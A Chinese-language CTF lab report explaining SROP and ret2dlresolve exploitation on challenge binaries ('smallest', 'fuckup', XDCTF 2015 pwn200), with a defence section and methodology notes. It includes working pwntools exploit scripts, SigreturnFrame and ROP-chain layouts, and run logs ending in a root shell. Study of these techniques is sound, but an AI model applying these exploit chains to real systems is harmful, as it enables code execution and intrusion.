题目给出的全部能力就是：**从标准输入读最多 0x400 字节到当前栈顶，然后返回。** 没有 `pop rdi; ret`，没有一个 `mov` 之外的 gadget，没有 `int 0x80`，没有 libc。

这是 SROP 的经典舞台：当程序只剩下"读 + 返回"时，唯一的出路是让**内核**替我们设置寄存器。

## 4.2 原理：`rt_sigreturn` 为什么是一个"万能 gadget"

### 4.2.1 信号返回帧

Linux 在内核向用户态递送信号时，并不只是"跳到一个 handler"这么简单。以 x86-64 为例，内核会先在用户栈上构造一个 **`rt_sigframe`**，大致包括：

```c
struct rt_sigframe {
    char __user *pretcode;   // 返回地址（restorer）
    struct ucontext uc;      // 保存的信号上下文
    struct siginfo info;     // 信号信息
    /* 可能还有 fpstate 扩展区 */
};
```

其中 `ucontext` 里最关键的成员是 `mcontext`（即 `struct sigcontext`），它按固定顺序保存了**全部通用寄存器、`rip`、`rsp`、`eflags` 和段寄存器**。随后内核把控制流交给用户注册的 handler；handler 返回时并不 `ret`，而是执行一段 restorer，把 `rax` 置为 **15** 并执行 `syscall`——这就是系统调用 `rt_sigreturn`。

`rt_sigreturn` 的语义是："把栈上这个 `sigcontext` 读回来，恢复成寄存器。"于是发生了一件对攻击者极其友好的事：

> **只要能让程序以 `rax = 15` 执行一条 `syscall`，并且栈顶是攻击者可控的 `sigcontext`，内核就会替我们把 `rax/rdi/rsi/rdx/rsp/rip` 等寄存器一次性设成任意值。**

这等价于一个"任意寄存器赋值"的超级 gadget，通常写作：

```asm
mov rax, 15 ; syscall    →  任意寄存器 := 栈上 sigcontext
```

### 4.2.2 为什么它可以绕过 NX、也不需要 gadget

传统 ROP 需要程序里存在以 `ret` 结尾的 `pop` 系列 gadget，每次只能设置一个寄存器，而且需要大量 gadget 才能凑出 `execve` 的参数。SROP 把这件工作**外包给了内核**：

* 不需要可执行的数据段（NX 无所谓）——攻击逻辑不在栈上执行，而是通过系统调用完成；
* 不需要 `pop` gadget——寄存器由内核从 `sigcontext` 里读；
* 一条 `syscall` 就能设置六个寄存器，链极短。

代价是：程序里必须能出现"`rax = 15` + `syscall`"这一组合，并且栈上能放下 `sigcontext`。`smallest` 正好两者都有——它有 `syscall` 指令，而且能往栈上任意写（`read(0, rsp, 0x400)`）。

### 4.2.3 本题的两个"卡点"

看似完美，实际有两处必须解决：

1. **怎么让 `rax = 15`？** 程序里没有 `mov rax, 15`，也没有 `inc rax`。唯一的办法是利用 `read` 的返回值：`read` 返回实际读到的字节数，读到 15 个字节，`rax` 就是 15。
2. **`sigcontext` 放在哪？** `rt_sigreturn` 从**当前 `rsp`** 读取 `sigcontext`，所以必须让 `rsp` 指向我们写好的 304 字节。而 `smallest` 的 `read` 目标永远是 `rsp` 本身，所以"把数据写到栈上"和"让 `rsp` 指向数据"是一回事。

## 4.3 可用原语与"普通 ROP 为什么不行"

先把不可能性说清楚，才能看出 SROP 的必然性。

程序入口 `0x4000b0` 时，`rsp` 指向内核布置的初始栈（`argc`、`argv`、`envp`、`auxv`）。第一条 `read(0, rsp, 0x400)` 会把我们的输入写到初始栈上，然后 `ret` 弹出输入的前 8 字节作为返回地址。

* 如果直接 `ret` 到 `0x4000b0`，`xor rax,rax` 会把 `rax` 清零，程序只是"再读一次"，没有进展；
* 如果 `ret` 到 `0x4000b3`，就跳过了 `xor rax,rax`，`rax` 保持上一次 `read` 的返回值——这就是 `rax` 可控的来源；
* 程序里没有任何 `pop` 语义的 gadget，**普通 ROP 在这里根本无法开始**（连第一个参数都设不了）。

所以解题路径只有一条：**用 `ret` 改低字节的"半个 gadget"制造 `rax`，再借 `rt_sigreturn` 拿回寄存器控制权。**

## 4.4 三段式利用

![图 3　408 字节 ELF 上的 SROP 三段式](figures/fig3_srop.png){width=95%}

整个利用分三段，每段都只做一件事，段与段之间靠栈上的数据衔接。

### 4.4.1 第一段：泄漏栈地址

目标：拿到一个**可写的栈地址**，供后面 `read` 落地。

```python
sh.send(p64(START) * 3)     # 24 字节：连续三次回到 0x4000b0
sh.send(b"\xb3")            # 只覆盖返回地址的最低字节
leak = sh.recv()            # write(1, rsp, 0x400) 的输出
stack_addr = u64(leak[8:16])
```

逐步看栈位置（设初始 `rsp = R`）：

| 步骤 | 动作 | 栈上的变化 |
|---|---|---|
| ① | `read(0, R, 0x400)` 读入 3 个 `p64(0x4000b0)` | `[R]=[R+8]=[R+16]=0x4000b0` |
| ② | `ret` 弹出 `[R]` → 回到 `0x4000b0`，`rsp=R+8` | `rax` 被 `xor` 清零 |
| ③ | 再 `read(0, R+8, 0x400)`，只送 1 字节 `0xb3` | `[R+8]` 的低字节 `0xb0 → 0xb3` |
| ④ | `read` 返回 1，`rax=1`；`ret` 弹出 `[R+8]=0x4000b3` | 跳过 `xor rax,rax`，`rax` 仍为 1 |
| ⑤ | 从 `0x4000b3` 执行：`edx=0x400, rsi=rsp, rdi=rax=1`，`syscall` | 变成 `write(1, rsp, 0x400)`，把栈内容打印出来 |

第 ⑤ 步的 `write` 就是泄漏：栈上除了我们写的地址，还有 `argv` 等初始栈数据，其中包含指向栈上字符串的指针。按 CTF-wiki 示例的做法，取泄漏数据的第 9~16 字节作为 `stack_addr`。这个值指向栈上的字符串区，是可写内存，后面前两段都会往它附近写。

这也是本题的第一个"手感"：**唯一的写原语是"写到 `rsp`"，所以任何"往别处写"的能力，都必须先把 `rsp` 挪过去。** 而 `rsp` 只能通过 `ret` 一格格地挪——1 次 `ret` 挪 8 字节。

### 4.4.2 第二段：第一个 `sigcontext`，把写原语升级成"任意地址读入"

目标：让 `read` 的目标地址由我们指定，并且在读完之后还能继续控制执行流。

```python
frame = SigreturnFrame()
frame.rax = constants.SYS_read   # 0  → read
frame.rdi = 0                    # fd = stdin
frame.rsi = stack_addr           # buf = 泄漏到的栈地址
frame.rdx = 0x400
frame.rsp = stack_addr           # 返回后 rsp 指向这里
frame.rip = SYSCALL_RET          # 0x4000be：直接执行 syscall
sh.send(p64(START) + b"a" * 8 + bytes(frame))
sh.send(p64(SYSCALL_RET) + b"\x00" * 7)
```

栈位置推导（承接上一步，此时 `rsp` 落在 `R+16` 附近）：

| 步骤 | 动作 | 结果 |
|---|---|---|
| ① | `read` 读入 `p64(START) + 8 字节 + frame`（8+8+304=320 字节） | `frame` 落在 `rsp+16` |
| ② | `ret` 弹出 `START` → 回到 `0x4000b0`，`rsp += 8` | 又一次 `read(0, rsp, 0x400)` |
| ③ | 送 15 字节：`p64(0x4000be) + 7 个 0x00` | `read` 返回 15 → **`rax = 15`** |
| ④ | `ret` 弹出 `0x4000be` → 执行 `syscall` | `rax=15` → **`rt_sigreturn`** |
| ⑤ | 内核对 `rsp` 指向的 304 字节做 `sigreturn` | `rax=0, rdi=0, rsi=stack_addr, rdx=0x400, rsp=stack_addr, rip=0x4000be` |
| ⑥ | 从 `0x4000be` 继续，执行 `syscall` | 即 `read(0, stack_addr, 0x400)` |

这里有两个容易被忽略的细节：

* **第三段送的是 15 字节而不是 8 字节**：`rax` 必须等于 15，而 `rax` 只能由 `read` 的返回值决定，所以必须"真读 15 个字节"。前 8 字节是 `ret` 要弹出的目标地址 `0x4000be`，后 7 字节是填充。
* **后 7 字节会覆盖 `sigcontext` 的前 7 字节**（`uc_flags`）。这是"结构性"的：`ret` 之后 `rsp` 恰好停在 `frame` 起点，而 `read` 又必须多读 7 字节。实测这些字节被覆盖不影响 `rt_sigreturn`（内核不使用 `uc_flags` 的低位），所以保持全 0 即可。

### 4.4.3 第三段：第二个 `sigcontext`，`execve("/bin/sh")`

第二段结束后，程序执行 `read(0, stack_addr, 0x400)`，即"把接下来的输入写到我们指定的栈地址"，读完继续 `ret`。现在一切都在我们手里了：往 `stack_addr` 写一个 `sigcontext`，再让它以 `rax=15` 进入 `rt_sigreturn`，就能直接 `execve`。

```python
frame2 = SigreturnFrame()
frame2.rax = constants.SYS_execve   # 59
frame2.rdi = stack_addr + SH_OFF    # 指向 "/bin/sh"
frame2.rsi = 0                      # argv = NULL
frame2.rdx = 0                      # envp = NULL
frame2.rsp = stack_addr
frame2.rip = SYSCALL_RET

payload = p64(START) + b"b" * 8 + bytes(frame2)
payload = payload.ljust(SH_OFF, b"\x00") + b"/bin/sh\x00"
sh.send(payload)
sh.send(p64(SYSCALL_RET) + b"\x00" * 7)
```

执行路径：`read` 写入 `p64(START)+8 字节+frame2+填充+"/bin/sh"` → `ret` 回到 `START` → 再次 `read` 读 15 字节把 `rax` 置 15 → `ret` 到 `syscall` → `rt_sigreturn` 恢复成 `execve("/bin/sh", NULL, NULL)` → shell。

**`SH_OFF = 0x200` 是这道题最隐蔽的一个坑。** 网上不少 writeup 把 `"/bin/sh"` 放在 `stack_addr + 0x120`，这是按早期 pwntools 的 `SigreturnFrame` 长度为 248 字节算的（16 + 248 = 0x108 < 0x120）。而 pwntools 4.15 生成的 amd64 `SigreturnFrame` 是 **304 字节**，`frame2` 从偏移 16 一直占到 320（0x140）。如果还把字符串放在 0x120，它会被 `frame2` 的尾部覆盖，`execve` 拿到的是垃圾指针，返回 `EFAULT`，然后程序 `ret` 到栈上垃圾地址直接 SIGSEGV——现象是"前两段都成功，最后一步莫名崩溃"。把字符串挪到 0x200 之后，问题消失。

## 4.5 `sigcontext` 字段与两个 frame 的取值

pwntools 的 `SigreturnFrame()` 生成的 amd64 帧长 304 字节，关键字段偏移（实测，可由 `bytes(frame)` 直接验证）：

| 偏移 | 字段 | frame 1（read） | frame 2（execve） |
|---|---|---|---|
| 0x00 | `uc_flags` | 0 | 0 |
| 0x08 | `&uc` | 0 | 0 |
| 0x10 | `uc_stack.ss_sp` | 0 | 0 |
| 0x28 | `r8` ~ `r15` | 0 | 0 |
| 0x68 | `rdi` | `0`（fd） | `stack_addr + 0x200` |
| 0x70 | `rsi` | `stack_addr`（buf） | `0`（argv） |
| 0x88 | `rdx` | `0x400`（count） | `0`（envp） |
| 0x90 | `rax` | `0`（SYS_read） | `59`（SYS_execve） |
| 0xa0 | `rsp` | `stack_addr` | `stack_addr` |
| 0xa8 | `rip` | `0x4000be` | `0x4000be` |
| 0xb8 | `csgsfs` | `0x33` | `0x33` |

两个 frame 的 `rip` 都写 `0x4000be`（`syscall` 指令本身），`rsp` 都写 `stack_addr`：这样 `sigreturn` 恢复现场后，**下一条要执行的指令就是 `syscall`**，而 `rax` 恰好是我们想做的系统调用号——"恢复现场"与"发起调用"严丝合缝地接在一起。这是 SROP 链的典型写法，值得单独记住。

## 4.6 系统调用链：把多个 sigcontext 串起来

`smallest` 实际用了**两个** sigcontext：第一个恢复寄存器以执行 `read`，第二个执行 `execve`。`execve` 成功后进程镜像被替换，因此不需要第三个 frame。但 SROP 还能把更多 frame 接成链，在一次利用中完成多次系统调用（例如先写内存、再改权限、最后执行）。

### 4.6.1 为什么一条 frame 只能做一件事

`rt_sigreturn` 恢复的是**上下文**，不是"指令序列"：

- 恢复后 `rax`/`rdi`/`rsi`/`rdx`/`rsp`/`rip` 全被写成 frame 里的值；
- 程序从 `rip` 继续，执行一条 `syscall`（32 位是 `int 0x80`）；
- 这条系统调用返回后，`rax` 被**返回值覆盖**，frame 已经用完，执行流落在 `syscall` 之后的那条指令上。

所以"一条 frame = 一次系统调用"是硬约束。要再来一次，必须**重新进入 `rt_sigreturn`**，也就是重新让 `rax = 15`（64 位）或 `eax = 119`（32 位）。

### 4.6.2 怎么"重新进入"：两种接续

| 接续方式 | 做法 | 用在哪 |
|---|---|---|
| 用返回值当触发号 | 让这条 syscall 是 `read`，读入 15（64 位）/119（32 位）字节，返回值正好就是 sigreturn 号；紧接着的指令若是 `syscall; ret` / `int 0x80; ret`，就自动再进一次 sigreturn | `smallest` 用的就是这一类 |
| 用 gadget 重设 eax | frame 的 `rip` 落在 `pop rax; …; syscall` 这类 gadget 上，由栈上的常量把 `rax` 设回 15 | 有现成 gadget 的程序 |

两种方式的共同点：**下一段 frame 必须落在上一段 syscall 的落点上**。`read` 写到哪，下一段 frame 就从哪开始；`mprotect`/`write` 不写新数据，下一段 frame 的位置由 frame 里的 `rsp` 直接指定。

### 4.6.3 一个三段链的例子：read → mprotect → execve

这是最经典的一条链，用于"目标区域不可执行、又想把数据写进去执行"的场景：

| 段 | 系统调用 | eax/rax | 参数 | 下一段 frame 落在 |
|---|---|---|---|---|
| ① | `read(0, bss, 0x100)` | 3 | ebx=0, ecx=bss, edx=0x100 | bss+0x100 |
| ② | `mprotect(bss, 0x1000, 7)` | 125 | ebx=bss&~0xfff, ecx=0x1000, edx=7 | bss+0x200 |
| ③ | `execve(bss, 0, 0)` | 11 | ebx=bss, ecx=0, edx=0 | 不再需要 |

`exp/srop_chain_frames.py` 把这三段的字段与偏移算了出来（只算布局，不执行）：

```text
链：read(0, bss, 0x100) → mprotect(bss, 0x1000, 7) → execve(bss)

===== ① read 第二阶段进 bss（frame 80 字节）
  eax  = 0x00000003    偏移 0x2c
  ebx  = 0x00000000    偏移 0x20
  ecx  = 0x0804ca60    偏移 0x28
  edx  = 0x00000100    偏移 0x24
  esp  = 0x0804cb60    偏移 0x1c
  eip  = 0x0804875f    偏移 0x38
```

三点要记住：

1. 每段 `eip` 都指向 `int 0x80`，`eax` 是**要执行的系统调用号**，`esp` 指向下一段 frame 的起点；
2. 第一段 `read` 把"第二段 frame + shellcode"一起写进 bss，所以第二段 frame 天然落在 bss+0x100；
3. `mprotect` 把 bss 改成可执行（`7 = rwx`）之后，第三段才能 `execve` 它。这就是"为什么需要链"的标准答案：**单条 `execve` 只能执行已经可执行的东西**。

### 4.6.4 为什么 `smallest` 不需要更长的链

- 它的目的用一条 `execve` 就达到了；
- 它没有可写段（见 2.4.1 的段表），"先写再改权限"的链在这里没有落脚点；
- 它连 `pop rax` 都没有（4.3 节），"用 gadget 重设 eax"那条路也走不通。

所以本题用两条 frame 完成 `read → execve`；`read` 的 15 字节返回值负责触发第二次 `rt_sigreturn`。它不需要额外的 `mprotect` 等系统调用。**更长的链是 SROP 的能力，不是每道题都必须用到。**

## 4.7 利用工具

ctf-wiki 的 SROP 页专门提了一句："在目前的 pwntools 中已经集成了对于 srop 的攻击。"这次复现用到的东西正好覆盖了那一节：

| 工具 | 用在哪 | 具体作用 |
|---|---|---|
| pwntools `SigreturnFrame` | 4.4 三段式 | 按字段名填（rax/rdi/rsi/rdx/rsp/rip），`bytes(frame)` 直接给出可发送的字节串，偏移由 pwntools 按 arch/kernel 选表 |
| pwntools `ELF` / `ROP` | 第 3 章各题、4.1 | 解析 PLT/GOT/symbols、搜索 `pop` 系列 gadget |
| ROPgadget | 3.3 ret2syscall | 交叉验证 gadget 地址 |
| checksec | 1.2、2.4.1 | 保护机制与段权限一览 |

用框架省掉了手算偏移，但**不能盲信默认值**，两条经验：

1. **版本差异**：pwntools 4.15 的 amd64 frame 是 304 字节，而不少老 writeup 按 248 字节算。按 0x120 放 `"/bin/sh"` 就会被 frame 尾部覆盖——4.4.3 的坑正是这么来的；
2. **架构差异**：32 位必须显式 `context.kernel = "i386"`，否则 `SigreturnFrame()` 直接报 "kernel architecture must be specified"（因为它要为 i386/i386-on-amd64 选不同的表）。

所以每次用之前打印一次 `len(bytes(frame))` 和关键字段偏移（本报告 4.5、4.6 的表格就是这么来的），比事后调 SIGSEGV 便宜得多。

## 4.8 题目：DEFCON 2015 Qualifier「fuckup」（静态分析，未实跑）

ctf-wiki 该页"题目"一栏给出的就是这道题，附件在 `challenges/srop/fakeup/fuckup`。它与 `smallest` 正好互补：`smallest` 是"没有可写段"，`fuckup` 是"有可写段，但 32 位、且没有现成的 `syscall; ret`"。

### 4.8.1 赛题条件（静态）

| 项目 | 结果 |
|---|---|
| 类型 | ELF32 / i386 / EXEC（非 PIE）/ **静态链接 + stripped** |
| 入口 | `0x8048094` |
| 段 | `R E @0x8048000`（0x3a60）+ **`RW @0x804ca60`**（0xb4，memsz 0x20f4） |
| `GNU_STACK` | `RW`（NX 生效） |
| 可用 gadget | `int 0x80 @0x804875f`、`pop eax; pop ebx; pop esi; ret @0x804908f`、`pop ebx; ret @0x8048838` |

### 4.8.2 32 位 SROP 与 64 位的差异

| 维度 | `smallest`（64 位） | `fuckup`（32 位） |
|---|---|---|
| 触发 sigreturn | `rax=15` + `syscall` | `eax=119` + `int 0x80` |
| frame 长度 | 304 字节 | 80 字节 |
| 关键字段 | `rax/rdi/rsi/rdx/rsp/rip` | `eax/ebx/ecx/edx/esp/eip` |
| 传参寄存器 | rdi / rsi / rdx | ebx / ecx / edx |
| 落点 | 只能借栈（无可写段） | 有 RW 段，可把字符串与 frame 放过去 |

同一份 `SigreturnFrame`，32 位下关键偏移是 `eax=0x2c`、`esp=0x1c`、`eip=0x38`（4.6.3 的脚本输出），与 64 位的 `rax=0x90`、`rsp=0xa0`、`rip=0xa8` 完全不同，**不能照抄**。

### 4.8.3 利用思路

1. 溢出控制返回地址（题目本意是栈上缓冲区的溢出）；
2. 用 `pop eax; pop ebx; pop esi; ret` 把 `eax` 置 119、跳到 `int 0x80`，触发 `sigreturn`；
3. frame 写 `execve("/bin/sh", 0, 0)`：`eax=11`、`ebx=字符串地址`、`ecx=edx=0`、`eip=int 0x80`；
4. 因为有 RW 段，"字符串 + frame"可以直接放在 `0x804ca60` 附近，不必像 `smallest` 那样先泄漏栈地址。

### 4.8.4 为什么这一节没有"拿到 shell"

32 位 SROP 同样要求内核真正执行 `int 0x80` 的 `rt_sigreturn` 分支。本机的 i386 目标跑在 qemu 模拟层上，与 4.9 节所述同样的原因，这一步不可靠。因此这一节给的是**赛题条件 + 可用原语 + 利用方案**，不是已验证结果；本报告里被验证过的 32 位结果只有第 3 章那 6 道（它们不依赖 sigreturn）。

## 4.9 运行结果

本节结果只属于 `smallest`（`fuckup` 只做了静态分析，见 4.8.4）。在本机 Docker 里，SROP 这一步会因为 Rosetta/`qemu-x86_64` 对 `rt_sigreturn` 的实现问题失败（详见 1.3 节）。换到原生 x86_64 Linux（TencentOS Server 4，内核 6.6）后，一次跑通：

```text
[*] 代码段只有 17 字节：ok
[+] Starting local process '/root/ex2a/challenges/srop/smallest/smallest'
[*] 泄漏到的前 32 字节：b000400000000000963d085dff7f0000a03d085dff7f0000b03d085dff7f0000
[+] 栈地址 = 0x7fff5d083d96
[*] 已投递第一个 sigcontext：read(0, 0x7fff5d083d96, 0x400)
[*] 触发 rt_sigreturn：内核按栈上的 sigcontext 装载寄存器
[*] 第二个 sigcontext：execve("/bin/sh", NULL, NULL)
PWNED
uid=0(root) gid=0(root) groups=0(root)
EXIT_OK
[✓] shell 取证成功
```

从泄漏数据可以直接看出第一段的机制：前 8 字节是 `b0 00 40 00 00 00 00 00`（`0x4000b0`，我们自己写进去的返回地址），第 9~16 字节是 `96 3d 08 5d ff 7f 00 00`（`0x7fff5d083d96`，栈上字符串指针）。这个值就是后面两段所有"写到哪"的坐标。

## 4.10 与其它 SROP 题目、与普通 ROP 的比较

**与 32 位 `fuckup`（2015 DEFCON）比较。** 具体差异见 4.8.2 的对照表（触发号、帧长度、字段顺序、落点各不同），两者的共同点是都把"设置寄存器"外包给了内核。

**与 ret2syscall 比较。** ret2syscall（第 3.3 节）也需要 `execve` 的四个寄存器，但它靠 `pop` gadget 一个个摆；`smallest` 里没有任何 `pop`，所以**普通 ROP 在它上面根本不存在**，SROP 不是"更优雅的解法"，而是"唯一可行的解法"。这也是 SROP 在真实漏洞利用中的定位：当程序小到只剩 `read` 和 `ret` 时，攻击者仍然能拿到图灵完备的表达能力。

**代价与限制。** SROP 要求"能控制 `rax=15` 并执行 `syscall`"，二者缺一不可。现代很多程序编译时把 `syscall` 指令压缩得很少，或者开启 seccomp 过滤掉 `rt_sigreturn`，SROP 就失效了。所以它更像是"最小程序上的最后一招"，而不是万能钥匙。

## 4.11 防御视角

从防守方看，这道题给出的启示比"又一个 ROP 变种"更重要：

1. **NX 只挡住了"执行数据"，没挡住"用数据指挥代码"。** SROP 全程没有执行栈上的字节，只是让内核读了一个结构体。要真正抬高门槛，需要 CET（影子栈）这类让 `ret` 不可劫持的硬件机制，或者干脆消灭"函数指针/返回地址可写"的漏洞面。
2. **`rt_sigreturn` 值得被 seccomp 单独对待。** 在容器/沙箱里限制系统调用白名单时，`rt_sigreturn` 常被忽略：它看起来只是"信号返回"，实际是任意寄存器写入。真实产品里可以用 seccomp-bpf 过滤 `rt_sigreturn`，或限制其调用时机。
3. **编译期防护的组合拳仍然有效。** 本题全部保护里只要补上 `-fstack-protector-all`（Canary），第一段的覆盖就会失败；补上 PIE 会让硬编码地址失效；补上 `-z noexecstack` 对 SROP 无效（它本来就不执行栈），但能挡住 ret2shellcode。**没有单一机制能同时挡住 7 道题**，这正是 2A 把 6+1 道题放在一起讲的原因。
4. **信息泄漏是很多攻击的起点。** 本题的第一段就是泄漏栈地址。任何能让攻击者读到栈/堆/库地址的 bug（格式化字符串、越界读、未初始化内存）都会把"需要猜"变成"精确计算"。

# 5 高级题二：ret2dlresolve

ctf-wiki 的 advanced-rop 下共有三个方向：`ret2dlresolve`、`ret2vdso`、`SROP`。第 4 章做完了 SROP，本章补上三者里理论最深的一个——**ret2dlresolve**：不泄漏 libc，而是**伪造一个符号，让动态链接器自己去解析 `system`**。

本章题目是 ctf-wiki 该页 32 位例子用的 **2015 XDCTF pwn200**，附件在 `challenges/ret2dlresolve/`；同一份源码编了 No/Partial/Full RELRO 三个版本，正好把"这种攻击怕什么"也一起测了。

## 5.1 赛题条件

源码只有 15 行，漏洞和"缺什么"都写在里面：

```c
void vuln() {
    char buf[100];
    setbuf(stdin, buf);
    read(0, buf, 256);          // 100 字节缓冲区读 256 字节 → 栈溢出
}
int main() {
    char buf[100] = "Welcome to XDCTF2015~!\n";
    setbuf(stdout, buf);
    write(1, buf, strlen(buf));
    vuln();
    return 0;
}
```

`vuln()` 里 `buf` 在 `ebp-0x6c`（反汇编 `lea eax,[ebp-0x6c]`），所以溢出偏移是 `0x6c+4 = 0x70`。程序的导入表里**只有三个函数**：`setbuf`、`read`、`write`——没有 `system`，也没有 `/bin/sh` 字符串。

三个版本的差别只在链接选项：

| 变体 | RELRO | Canary | NX | PIE | 能否 ret2dlresolve |
|---|---|---|---|---|---|
| `main_no_relro_32` | No RELRO | 无 | 开 | 无 | ✅ 可以（`.dynamic` 可写） |
| `main_partial_relro_32` | Partial RELRO | 无 | 开 | 无 | ✅ 可以（借助 PLT0 / 假重定位） |
| `main_full_relro_32` | Full RELRO（`BIND_NOW`） | 无 | 开 | 无 | ❌ 启动时全部绑定，没有"待解析"的符号 |

`.rel.plt` 里有 5 条 `R_386_JUMP_SLOT`（`setbuf`/`read`/`strlen`/`__libc_start_main`/`write`），而 Full RELRO 版本多了 `BIND_NOW` 标记——这张表就是本章的"分水岭"。

## 5.2 原理：延迟绑定与符号解析

程序第一次调用 `read@plt` 时，PLT 里那条跳转还指向"下一条指令"，于是把**重定位项的偏移**压栈、跳到 `PLT0`，由 `PLT0` 调用动态链接器的：

```text
_dl_runtime_resolve(link_map, reloc_offset)
```

链接器拿到 `reloc_offset` 后，去三张表里查：

| 表 | 动态段里的指针 | 作用 |
|---|---|---|
| 重定位表 `.rel.plt` | `DT_JMPREL` | 第 `reloc_offset` 项：`r_offset`（GOT 位置）、`r_info`（符号下标 + 类型） |
| 符号表 `.dynsym` | `DT_SYMTAB` | 第 `r_info>>8` 项：`st_name`（名字在字符串表里的偏移） |
| 字符串表 `.dynstr` | `DT_STRTAB` | 从 `st_name` 开始的那串字节，就是符号名 |

然后它按名字去 libc 里找，把结果写进 `r_offset` 指向的 GOT 项，再跳过去执行。

**关键点在于：链接器完全信任这三张表。** 它不校验"这个符号是不是程序真的导入过"，只看表里写的是什么名字。于是攻击者可以自己造一张表，写上一个程序从没导入过的名字——`system`。

## 5.3 攻击思路：伪造三张表

要骗过链接器，需要伪造三个东西，并把 `.dynamic` 里的三个指针指过去（No RELRO 下 `.dynamic` 是可写的）：

| 伪造物 | 内容 | 要点 |
|---|---|---|
| 假 `.dynstr` | `"system\x00"` | 名字必须是目标函数 |
| 假 `.dynsym` | 一项：`st_name` 指到 `"system"`、`st_info` 标成 `FUNC` | `st_value` 无所谓，链接器会重新解析 |
| 假 `.rel.plt` | 一项：`r_offset` = 一个可写地址、`r_info` = 假符号下标，类型 `R_386_JUMP_SLOT` | 解析成功后 `system` 的地址会写进 `r_offset` |

再加两个小件：把 `DT_STRTAB`/`DT_SYMTAB`/`DT_JMPREL` 改成假表的地址；在最后放一个 `"/bin/sh"` 作为参数。

**三层 RELRO 的差别在这里体现得最清楚：**

- **No RELRO**：`.dynamic` 可写，直接改三个指针，一次解析成功；
- **Partial RELRO**：`.dynamic` 与 GOT 只读，但 `.rel.plt` 之后的区域仍可写，可以伪造重定位表、借 `PLT0` 走一遍解析（pwntools 的 `ret2dlresolve` 会自动处理这种情形）；
- **Full RELRO**：`BIND_NOW` 让所有符号在启动时就解析完，`PLT0` 那条延迟绑定路径根本不会被走到，**这招直接失效**。

## 5.4 利用实现

用 pwntools 的 `Ret2dlresolvePayload`，它把"三张假表 + 跳板"打包成一段数据，并给出可以调的 ROP 链：

```python
dlresolve = Ret2dlresolvePayload(elf, symbol="system", args=["/bin/sh"])
rop = ROP(elf)
rop.read(0, dlresolve.data_addr, len(dlresolve.payload))  # 先读入伪造数据
rop.ret2dlresolve(dlresolve)                              # 再让链接器解析 system
sh.send(flat({0x70: rop.chain()}))
sh.send(dlresolve.payload)
```

生成的链只有 36 字节，落在 `0x8049e00` 附近（`.bss`）：

```text
0x0000:        0x8048370 read(0, 0x8049e00)
0x0004:        0x804862a <adjust @0x10> pop edi; pop ebp; ret
0x0008:              0x0 arg0
0x000c:        0x8049e00 arg1
0x0010:        0x8048350 [plt_init] system(0x8049e24)
0x0014:           0x1b18 [dlresolve index]
0x0018:          b'gaaa' <return address>
0x001c:        0x8049e24 arg0
```

`[plt_init]` 就是 `PLT0`，`0x1b18` 是伪造重定位项相对 `DT_JMPREL` 的偏移；解析完成后跳到 `system`，参数 `0x8049e24` 正是我们塞进去的 `"/bin/sh"`。

## 5.5 结果

| 变体 | 结果 | 说明 |
|---|---|---|
| No RELRO | ✅ 拿到 shell | `.dynamic` 可写，三张表一次改成 |
| Partial RELRO | ✅ 拿到 shell | 借 `PLT0` 与假重定位表完成解析 |
| Full RELRO | ❌ 未触发 | `BIND_NOW` 下没有延迟绑定路径 |

```text
[*] 保护：RELRO:      No RELRO | Stack:      No canary found | NX:         NX enabled | PIE:        No PIE (0x8048000) | Stripped:   No
[*] read@plt = 0x8048370, write@plt = 0x80483a0, 溢出偏移 = 0x70
[*] 伪造数据落在 0x8049e00，长度 44 字节
[*] 第一阶段链长 36 字节：read 到 bss → 触发符号解析
PWNED
uid=0(root) gid=0(root) groups=0(root)
EXIT_OK
[✓] shell 取证成功
```

Full RELRO 版本会打印"Full RELRO 下 ret2dlresolve 不可用（这是对照组）"后退出——这不是失败，而是对照组该有的结果。

## 5.6 与 ret2libc 的比较、以及防御

| 维度 | ret2libc（第 3 章） | ret2dlresolve（本章） |
|---|---|---|
| 需要先泄漏 libc 地址 | 需要（除 ret2libc1 这种"system 在程序里"的特例） | **不需要** |
| 依赖什么 | 程序里有 `system@plt` 或能算 libc base | 延迟绑定机制还在（非 Full RELRO） |
| 受 RELRO 影响 | Full RELRO 只是让 GOT 只读，`system` 仍可调 | Full RELRO **直接失效** |
| 稳定度 | 高（泄漏一次即可） | 中（伪造的表必须完全对齐：偏移、对齐、类型） |
| 报告里的位置 | 3.4–3.6 | 5.5 |

**防御上，Full RELRO + `BIND_NOW` 是唯一"精准针对"这个技巧的手段**：它不阻止你溢出，也不阻止你 ROP，只是让"链接器替我解析一个任意名字"这件事不再可能。这也解释了一个常见现象——现代发行版默认开启 Full RELRO，于是 ret2dlresolve 在真实目标上越来越少见到，但在 CTF 与老系统里仍然是必须掌握的一条路。

补充两点：
1. 静态链接程序完全没有动态解析过程，这招不适用；
2. Partial RELRO 下 pwntools 能自动处理，但手工实现需要额外处理 GOT 只读的问题（先改 GOT 里某项，或借已有的解析结果），这也是 ctf-wiki 在 Partial RELRO 例子之后还给了多份 `stage*.py` 的原因。

# 6 方法论复盘

课件第 115 页给了三条技术分享建议：先描述好赛题条件、`How` 比 `What` 重要、要有不同思路的比较和 best practice。下面按这三条来。

## 6.1 拿到一个二进制之后的固定流程

九道题（6 道基础 + SROP + ret2dlresolve 三种变体）走下来，流程高度一致，可以固化成 7 步：

1. **认环境**：`file` / `readelf -h`，确认位数、静态还是动态、有没有 libc 附件；
2. **看保护**：`checksec`，把 RELRO / Canary / NX / PIE / ASLR 五项写成一行结论；
3. **找漏洞**：反汇编找 `gets`、`strcpy`、`scanf("%s")` 这类无边界写；确认缓冲区到返回地址的偏移（gdb 实测，不要只信 IDA 的注释）；
4. **盘点现成要素**：程序里有没有 `system`、`/bin/sh`、`execve` 链、可执行段、可写段、`syscall`/`int 0x80`；
5. **算缺口**：把"要完成 execve 所需的东西"和"程序里已有的东西"做差；
6. **选补缺手段**：缺口是字符串 → 用 `gets` 写；缺口是 libc 地址 → 泄漏 + 计算；缺口是寄存器设置能力 → gadget 或 SROP；
7. **工程化收尾**：地址尽量从 ELF 解析、关键常量加断言、写一次能一键复现的脚本。

这 7 步对应到记录里：第 4 步决定"能不能直接打"，第 5 步决定"链有多长"，第 6 步决定"用什么技术"，其余都是体力活。

## 6.2 不同思路的比较

同一道题往往有多条路，选哪条取决于"代价"和"稳定性"。几处真实取舍：

| 场景 | 可选思路 | 取舍 |
|---|---|---|
| ret2libc3 泄漏哪个符号 | `puts` / `printf` / `write` | `puts` 最简单（一次调用、格式固定）；`printf` 需要注意格式化字符串；`write` 需要三个参数，链更长 |
